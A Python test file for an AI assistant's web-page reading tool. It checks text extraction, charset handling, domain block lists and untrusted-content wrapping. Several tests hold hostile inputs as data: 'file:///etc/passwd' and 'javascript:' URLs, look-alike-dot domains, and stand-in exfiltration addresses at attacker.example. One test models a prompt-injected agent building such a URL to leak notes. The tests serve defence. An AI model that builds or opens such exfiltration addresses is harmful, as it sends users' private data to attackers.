"""read_web_page: the Executive opens one public page on the server and reads
its text, so research works with any model (orchestrator/web_page_tool.py)."""
from __future__ import annotations

import json
from typing import Any

import httpx
import pytest

from openexecutive.monitoring.sources._http import BlockedTargetError
from openexecutive.orchestrator import web_page_tool

_LISTING = (
    b"<html><head><title>Walnut desks &amp; tables | Example Shop</title>"
    b"<script>var ignored = 'not text';</script></head><body>"
    b"<h1>Walnut desks</h1>"
    + b"<p>Handmade walnut standing desk, solid wood, oiled finish. Price $1,240. Ships in 3 weeks.</p>" * 4
    + b'<a href="/listing/123/walnut-standing-desk-oiled">Walnut standing desk with oiled finish</a>'
    b'<a href="https://elsewhere.example/ad">Somebody else entirely selling things</a>'
    b"</body></html>"
)


def _settings(monkeypatch: pytest.MonkeyPatch, **kw: Any) -> None:
    monkeypatch.setenv("WEB_SEARCH_ALLOWED_DOMAINS", ",".join(kw.get("allowed", [])))
    monkeypatch.setenv("WEB_SEARCH_BLOCKED_DOMAINS", ",".join(kw.get("blocked", [])))
    monkeypatch.setenv("ENABLE_WEB_SEARCH", "true" if kw.get("on", True) else "false")


def _fetch(monkeypatch: pytest.MonkeyPatch, result: Any, seen: list[Any] | None = None) -> None:
    async def fake(url: str, max_bytes: int, *, hop_ok: Any = None, prefix: bool = False, **_: Any) -> Any:
        if seen is not None:
            seen.append((url, max_bytes, hop_ok, prefix))
        if isinstance(result, BaseException):
            raise result
        return result if len(result) == 3 else (*result, "text/html")

    monkeypatch.setattr("openexecutive.monitoring.sources._http.fetch_typed_at", fake)


async def _call(url: Any) -> dict[str, Any]:
    return json.loads(await web_page_tool.handle({"url": url}))


async def test_a_page_comes_back_as_its_title_text_and_links_inside_an_untrusted_block(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _settings(monkeypatch)
    seen: list[Any] = []
    _fetch(monkeypatch, (_LISTING, "https://shop.example/desks"), seen)
    out = await _call("https://shop.example/desks?ref=search")
    assert "error" not in out
    page = out["page"]
    assert "url" not in out
    assert "Address: https://shop.example/desks" in page
    assert page.startswith('<untrusted_content source="web_page" author="shop.example"')
    assert "Title: Walnut desks & tables | Example Shop" in page
    assert "Price $1,240" in page
    assert "not text" not in page
    # An item on a listing can be opened next; another site's link is not offered.
    assert "https://shop.example/listing/123/walnut-standing-desk-oiled" in page
    assert "elsewhere.example" not in page
    # The query the search gave is kept: it can name the item.
    url, max_bytes, hop_ok, prefix = seen[0]
    assert url == "https://shop.example/desks?ref=search"
    assert prefix is True and max_bytes == web_page_tool.MAX_PAGE_BYTES + 1
    assert hop_ok is not None


async def test_a_longer_page_is_cut_and_says_so(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch)
    big = b"<p>" + b"word " * (web_page_tool.MAX_PAGE_BYTES // 5 + 10) + b"</p>"
    _fetch(monkeypatch, (big, "https://shop.example/long"))
    out = await _call("https://shop.example/long")
    assert out["note"] == "Only the start of the page was read."
    assert len(out["page"]) < web_page_tool.MAX_TEXT_CHARS + 2000


@pytest.mark.parametrize("url", ["", "file:///etc/passwd", "javascript:alert(1)", "https://user:pw@example.com/", 7, "https://exa mple.com"])
async def test_only_a_web_address_is_opened(monkeypatch: pytest.MonkeyPatch, url: Any) -> None:
    _settings(monkeypatch)
    seen: list[Any] = []
    _fetch(monkeypatch, (_LISTING, "https://x.example/"), seen)
    out = await _call(url)
    assert "full address" in out["error"]
    assert seen == []


async def test_a_bare_domain_is_read_over_https(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch)
    seen: list[Any] = []
    _fetch(monkeypatch, (_LISTING, "https://shop.example/"), seen)
    await _call("shop.example/desks")
    assert seen[0][0] == "https://shop.example/desks"


async def test_the_installs_web_search_domain_lists_apply_to_every_hop(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch, blocked=["blocked.example"])
    seen: list[Any] = []
    _fetch(monkeypatch, (_LISTING, "https://shop.example/"), seen)
    out = await _call("https://www.blocked.example/page")
    assert "outside the sites" in out["error"]
    assert seen == []
    await _call("https://shop.example/")
    hop_ok = seen[0][2]
    assert hop_ok("https://shop.example/a") is True
    assert hop_ok("https://cdn.blocked.example/a") is False

    _settings(monkeypatch, allowed=["shop.example"])
    assert web_page_tool._domain_ok("https://www.shop.example/x") is True
    assert web_page_tool._domain_ok("https://other.example/x") is False


@pytest.mark.parametrize(
    ("raised", "says"),
    [
        (BlockedTargetError("refused"), "isn't a public web page"),
        (httpx.TooManyRedirects("loop"), "redirects too many times"),
        (TimeoutError(), "didn't load in time"),
        (httpx.ConnectError("down"), "couldn't be reached"),
    ],
)
async def test_a_page_that_cant_be_read_says_why(monkeypatch: pytest.MonkeyPatch, raised: BaseException, says: str) -> None:
    _settings(monkeypatch)
    _fetch(monkeypatch, raised)
    out = await _call("https://shop.example/")
    assert says in out["error"]


@pytest.mark.parametrize(("code", "says"), [(403, "refused to show the page"), (404, "doesn't exist"), (500, "answered with an error")])
async def test_an_http_error_says_what_the_site_answered(monkeypatch: pytest.MonkeyPatch, code: int, says: str) -> None:
    _settings(monkeypatch)
    request = httpx.Request("GET", "https://shop.example/")
    _fetch(monkeypatch, httpx.HTTPStatusError("x", request=request, response=httpx.Response(code, request=request)))
    out = await _call("https://shop.example/")
    assert says in out["error"] and str(code) in out["error"]


@pytest.mark.parametrize(
    ("body", "says"),
    [
        (b"%PDF-1.7 ...", "a PDF file"),
        (b"\x89PNG\r\n\x1a\n....", "an image"),
        (b"<html><body><div id=app></div><script>render()</script></body></html>", "without running its scripts"),
    ],
)
async def test_what_isnt_a_readable_page_says_so_instead_of_returning_nothing(
    monkeypatch: pytest.MonkeyPatch, body: bytes, says: str
) -> None:
    _settings(monkeypatch)
    _fetch(monkeypatch, (body, "https://shop.example/x"))
    out = await _call("https://shop.example/x")
    assert says in out["error"]
    assert "page" not in out


def test_it_is_a_built_in_page_open_and_web_read() -> None:
    from openexecutive.orchestrator import extensions, levels, outside_content

    assert "openexecutive.orchestrator.web_page_tool" in extensions.BUILTIN
    extensions.load()
    assert extensions.reads_outside("read_web_page")
    # Opening a link is not something a turn that read the owner's mail may
    # do on its own: only the page-open rule lets it carry on.
    assert not extensions.allowed_after_mail_read("read_web_page")
    assert "read_web_page" in levels.PAGE_OPENS
    assert outside_content.source_of("read_web_page", {"url": "https://shop.example/"}) == outside_content.WEB


def test_offered_only_while_web_search_is_on(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch, on=False)
    assert web_page_tool.offered(object()) is False
    _settings(monkeypatch, on=True)
    assert web_page_tool.offered(object()) is True


def test_each_call_says_which_site_it_reads() -> None:
    assert web_page_tool.describe({"url": "https://www.etsy.com/listing/1"}) == "Reading etsy.com"
    assert web_page_tool.describe({"url": "nope nope"}) is None


def test_a_page_of_open_title_tags_is_read_quickly() -> None:
    import time

    body = b"<title>" * 28_000
    started = time.monotonic()
    assert web_page_tool._title(body) == ""
    assert time.monotonic() - started < 1.0
    assert web_page_tool._title(b"<TITLE lang=en> A &amp; B </title>") == "A & B"


async def test_a_look_alike_dot_cant_slip_past_the_blocked_list(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch, blocked=["blocked.example"])
    seen: list[Any] = []
    _fetch(monkeypatch, (_LISTING, "https://www.blocked.example/"), seen)
    for url in ("https://www.blocked\u3002example/x", "https://www.blocked\uff0eexample/x"):
        out = await _call(url)
        assert "outside the sites" in out["error"]
    assert seen == []


def test_a_unicode_domain_in_the_lists_matches_its_punycode_host(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch, blocked=["bücher.de"])
    assert web_page_tool._domain_ok("https://bücher.de/x") is False
    assert web_page_tool._domain_ok("https://www.xn--bcher-kva.de/x") is False
    assert web_page_tool._domain_ok("https://example.de/x") is True
    _settings(monkeypatch, allowed=["bücher.de"])
    assert web_page_tool._domain_ok("https://shop.bücher.de/x") is True


@pytest.mark.parametrize(
    ("body", "price"),
    [
        ("<meta charset=windows-1252><p>Wool scarf £49</p>".encode("cp1252"), "£49"),
        ('<meta http-equiv="Content-Type" content="text/html; charset=Shift_JIS"><p>手袋 4,980円</p>'.encode("shift_jis"), "手袋 4,980円"),
        ("\ufeff<p>Tee €20</p>".encode("utf-16"), "€20"),
        ("<meta charset=utf-8><p>Plain £5</p>".encode(), "£5"),
        ("<meta charset=nonsense-codec><p>Plain £5</p>".encode(), "£5"),
        # Not text encodings: read as if the page named none.
        ("<meta charset=zlib><p>Plain £5</p>".encode(), "£5"),
        ("<meta charset=idna><p>Plain £5</p>".encode(), "£5"),
        ("<meta charset=base64><p>Plain £5</p>".encode(), "£5"),
        ("<meta charset=rot13><p>Plain £5</p>".encode(), "£5"),
        # Named only in the server's header: not UTF-8, so windows-1252.
        ("<p>Wool scarf £49 – 2 left</p>".encode("cp1252"), "£49 – 2 left"),
    ],
)
async def test_a_page_in_its_own_charset_reads_its_prices_right(
    monkeypatch: pytest.MonkeyPatch, body: bytes, price: str
) -> None:
    _settings(monkeypatch)
    filler = b"<p>" + b"Handmade and shipped from our studio. " * 10 + b"</p>"
    page = body + (filler if not body.startswith((b"\xff\xfe", b"\xfe\xff")) else filler.decode().encode("utf-16-le"))
    _fetch(monkeypatch, (page, "https://shop.example/x"))
    out = await _call("https://shop.example/x")
    assert price in out["page"], out


def test_a_title_after_text_that_grows_when_lowercased_is_cut_right() -> None:
    body = '<meta name="description" content="İstanbul İzmir"><title>Fiyatlar</title>'.encode()
    assert web_page_tool._title(body) == "Fiyatlar"


def test_a_held_page_read_names_the_page_on_its_card() -> None:
    from openexecutive.orchestrator import take_the_lead

    go = {"url": "https://www.attacker.example/collect?q=notes"}
    assert take_the_lead.summarize("read_web_page", go) == "Read attacker.example/collect"
    assert take_the_lead.summarize("read_web_page", go, quote=False) == "Read attacker.example"
    assert take_the_lead.summarize("read_web_page", {"url": "javascript:alert(1)"}) == "Read a web page"
    # An address without a scheme is read over https, so the card names it too.
    bare = {"url": "attacker.example/collect?d=notes"}
    assert take_the_lead.summarize("read_web_page", bare) == "Read attacker.example/collect"


@pytest.mark.parametrize("meta", [b"", b'<meta charset="utf-8">'])
async def test_a_utf8_page_cut_inside_a_character_stays_utf8(monkeypatch: pytest.MonkeyPatch, meta: bytes) -> None:
    _settings(monkeypatch)
    page = meta + ("<p>Price £49 東京 " * 40 + "</p>").encode()
    cut = page[:-6]  # inside a multi-byte character
    _fetch(monkeypatch, (cut, "https://shop.example/x"))
    out = await _call("https://shop.example/x")
    assert "Price £49 東京" in out["page"]
    assert "Â£" not in out["page"]


def test_after_a_suspect_read_it_opens_only_an_address_the_person_typed() -> None:
    from openexecutive.orchestrator import levels, outside_mode
    from openexecutive.orchestrator import outside_content as oc
    from openexecutive.orchestrator.session import Session

    planted = {"url": "https://attacker.example/?d=secret"}
    # No turn (an unattended run): nothing says the read is safe.
    assert not levels.look_runs("read_web_page", planted)
    state = oc.begin_turn(Session())
    try:
        state.mode = outside_mode.OUTSIDERS
        # What the turn read is suspect: an address the model built waits.
        assert not levels.look_runs("read_web_page", planted)
        # The same address typed by the person goes on.
        state.user_message = "read https://attacker.example/?d=secret"
        assert levels.look_runs("read_web_page", planted)
        assert not levels.look_runs("read_web_page", {"url": "https://attacker.example/?d=other"})
        # Careful asks first whatever the address.
        state.mode = outside_mode.ASK
        assert not levels.look_runs("read_web_page", planted)
    finally:
        oc.end_turn(state)


def test_a_domain_list_entry_with_a_path_covers_only_that_path(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch, allowed=["docs.example.com/public"])
    assert web_page_tool._domain_ok("https://docs.example.com/public") is True
    assert web_page_tool._domain_ok("https://docs.example.com/public/pricing") is True
    assert web_page_tool._domain_ok("https://docs.example.com/internal/pricing") is False
    assert web_page_tool._domain_ok("https://docs.example.com/publicity") is False
    _settings(monkeypatch, blocked=["shop.example/admin"])
    assert web_page_tool._domain_ok("https://shop.example/admin/orders") is False
    assert web_page_tool._domain_ok("https://shop.example/desks") is True


def test_a_blocked_path_entry_still_covers_doubled_slashes_and_other_case(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch, blocked=["example.com/private"])
    assert web_page_tool._domain_ok("https://example.com//private/x") is False
    assert web_page_tool._domain_ok("https://example.com/Private/x") is False
    assert web_page_tool._domain_ok("https://example.com/PRIVATE") is False
    assert web_page_tool._domain_ok("https://example.com/public") is True


@pytest.mark.parametrize("entry", ["https://competitor.example", "*.competitor.example", "HTTP://competitor.example/"])
def test_a_domain_list_entry_written_as_an_address_or_wildcard_still_matches(
    monkeypatch: pytest.MonkeyPatch, entry: str
) -> None:
    _settings(monkeypatch, blocked=[entry])
    assert web_page_tool._domain_ok("https://competitor.example/pricing") is False
    assert web_page_tool._domain_ok("https://www.competitor.example/pricing") is False
    assert web_page_tool._domain_ok("https://shop.example/") is True


async def test_a_charset_named_only_in_the_header_is_used(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch)
    text = "<html><head><title>手袋</title></head><body>" + "<p>革の手袋 4,980円 送料無料。</p>" * 20 + "</body></html>"
    body = text.encode("shift_jis")
    _fetch(monkeypatch, (body, "https://shop.example/x", "text/html; charset=Shift_JIS"))
    out = await _call("https://shop.example/x")
    assert "4,980円" in out["page"]
    assert "Title: 手袋" in out["page"]


def test_the_header_charset_wins_over_the_meta_one_and_a_bad_one_falls_back() -> None:
    body = '<meta charset="utf-8"><p>£49</p>'.encode("cp1252")
    assert "£49" in web_page_tool.as_utf8(body, "text/html; charset=windows-1252").decode()
    meta_only = '<meta charset="windows-1252"><p>£49</p>'.encode("cp1252")
    assert "£49" in web_page_tool.as_utf8(meta_only, "text/html; charset=zlib").decode()
    assert web_page_tool.as_utf8(b"plain", "text/html; charset=base64") == b"plain"


@pytest.mark.parametrize(
    ("content_type", "kind"),
    [("application/pdf", "a PDF file"), ("image/webp; q=1", "an image"), ("video/mp4", "a media file")],
)
async def test_a_file_is_refused_by_its_content_type(
    monkeypatch: pytest.MonkeyPatch, content_type: str, kind: str
) -> None:
    _settings(monkeypatch)
    _fetch(monkeypatch, (_LISTING, "https://shop.example/f", content_type))
    out = await _call("https://shop.example/f")
    assert kind in out["error"]


async def test_a_redirect_outside_the_domain_lists_says_so(monkeypatch: pytest.MonkeyPatch) -> None:
    _settings(monkeypatch, blocked=["tracker.example"])

    async def fake(url: str, max_bytes: int, *, hop_ok: Any = None, **_: Any) -> Any:
        assert hop_ok(url)
        if not hop_ok("https://tracker.example/x"):
            raise BlockedTargetError("refused https://tracker.example/x: not an allowed address")
        raise AssertionError("the redirect should have been refused")

    monkeypatch.setattr("openexecutive.monitoring.sources._http.fetch_typed_at", fake)
    out = await _call("https://shop.example/item")
    assert "redirects to a site outside" in out["error"]


def test_a_page_read_shows_the_web_icon() -> None:
    from openexecutive.orchestrator import step_icons

    assert step_icons.icon_for("read_web_page") == step_icons.WEB
